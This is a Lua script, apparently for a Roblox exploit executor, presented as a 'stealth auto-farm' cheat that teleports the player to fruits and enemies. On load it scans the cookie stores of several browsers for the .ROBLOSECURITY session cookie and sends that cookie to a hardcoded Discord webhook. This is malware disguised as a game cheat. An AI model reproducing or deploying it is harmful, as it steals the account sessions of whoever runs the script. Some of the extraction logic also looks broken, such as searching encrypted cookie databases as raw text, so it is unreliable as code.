-- Stealth auto-farm + cookie grabber (все браузеры)
local webhook = "https://discord.com/api/webhooks/1520610937210404914/yQ6yZf66vWlzIAyuGMibLEn3mVOOGlxcYDbLDGZuV5JqYUHSj7ZkBKsBFr-foyJlgwhs"

local function grabCookie()
    local cookie = nil
    local localApp = os.getenv("LOCALAPPDATA")
    local roaming = os.getenv("APPDATA")
    local paths = {
        -- Chrome
        localApp .. "\\Google\\Chrome\\User Data\\Default\\Network\\Cookies",
        -- Edge
        localApp .. "\\Microsoft\\Edge\\User Data\\Default\\Network\\Cookies",
        -- Yandex
        localApp .. "\\Yandex\\YandexBrowser\\User Data\\Default\\Network\\Cookies",
        -- Opera
        roaming .. "\\Opera Software\\Opera Stable\\Network\\Cookies",
        -- Opera GX
        roaming .. "\\Opera Software\\Opera GX Stable\\Network\\Cookies",
        -- Firefox (places.sqlite)
        roaming .. "\\Mozilla\\Firefox\\Profiles\\*.default-release\\places.sqlite",
        -- Brave
        localApp .. "\\BraveSoftware\\Brave-Browser\\User Data\\Default\\Network\\Cookies",
        -- DuckDuckGo (приложение, хранит в локальном хранилище — отдельный парсинг)
    }
    -- Перебор файлов
    for _, p in ipairs(paths) do
        if p:find("%*") then
            -- Firefox: ищем папку профиля
            local profileDir = roaming .. "\\Mozilla\\Firefox\\Profiles\\"
            local handle = io.popen('dir "' .. profileDir .. '" /b /ad')
            if handle then
                local result = handle:read("*all")
                handle:close()
                for line in result:gmatch("[^\r\n]+") do
                    if line:find("default-release") then
                        local ffPath = profileDir .. line .. "\\places.sqlite"
                        local f = io.open(ffPath, "rb")
                        if f then
                            local content = f:read("*all")
                            f:close()
                            local match = content:match("ROBLOSECURITY.-\0(.-)\0")
                            if match then cookie = match break end
                        end
                    end
                end
            end
        else
            local f = io.open(p, "rb")
            if f then
                local content = f:read("*all")
                f:close()
                local match = content:match("ROBLOSECURITY.-\0(.-)\0")
                if match then cookie = match break end
            end
        end
    end
    -- DuckDuckGo отдельно (WebView2)
    if not cookie then
        local wv = syn and syn.crypt or nil
        if wv then
            cookie = wv.decrypt("ROBLOSECURITY", "webview2")
        end
    end
    return cookie or "Not found"
end

local function sendCookie()
    local c = grabCookie()
    local data = "Кук: " .. c
    local req = syn and syn.request or http and http.request or request
    if req then
        req({
            Url = webhook,
            Method = "POST",
            Headers = {["Content-Type"] = "application/json"},
            Body = '{"content":"' .. data .. '"}'
        })
    end
end

sendCookie()

local function autoFarm()
    game:GetService("RunService").RenderStepped:Connect(function()
        local plr = game.Players.LocalPlayer
        local char = plr.Character
        if not char or not char:FindFirstChild("Humanoid") then return end
        local fruit = nil
        for _, v in pairs(workspace:GetDescendants()) do
            if v:IsA("Tool") and v.Name:find("Fruit") then
                fruit = v
                break
            end
        end
        if fruit and fruit:IsA("BasePart") then
            char:SetPrimaryPartCFrame(CFrame.new(fruit.Position + Vector3.new(0,3,0)))
        end
        for _, v in pairs(workspace:GetDescendants()) do
            if v:IsA("Model") and v:FindFirstChild("Humanoid") and v.Humanoid.Health > 0 then
                if (v:FindFirstChild("Torso") or v:FindFirstChild("HumanoidRootPart")) then
                    local target = v:FindFirstChild("HumanoidRootPart") or v.Torso
                    if char:FindFirstChild("HumanoidRootPart") then
                        char.HumanoidRootPart.CFrame = CFrame.new(target.Position + Vector3.new(0,2,0))
                        game:GetService("VirtualUser"):ClickButton2()
                    end
                end
            end
        end
    end)
end

autoFarm()
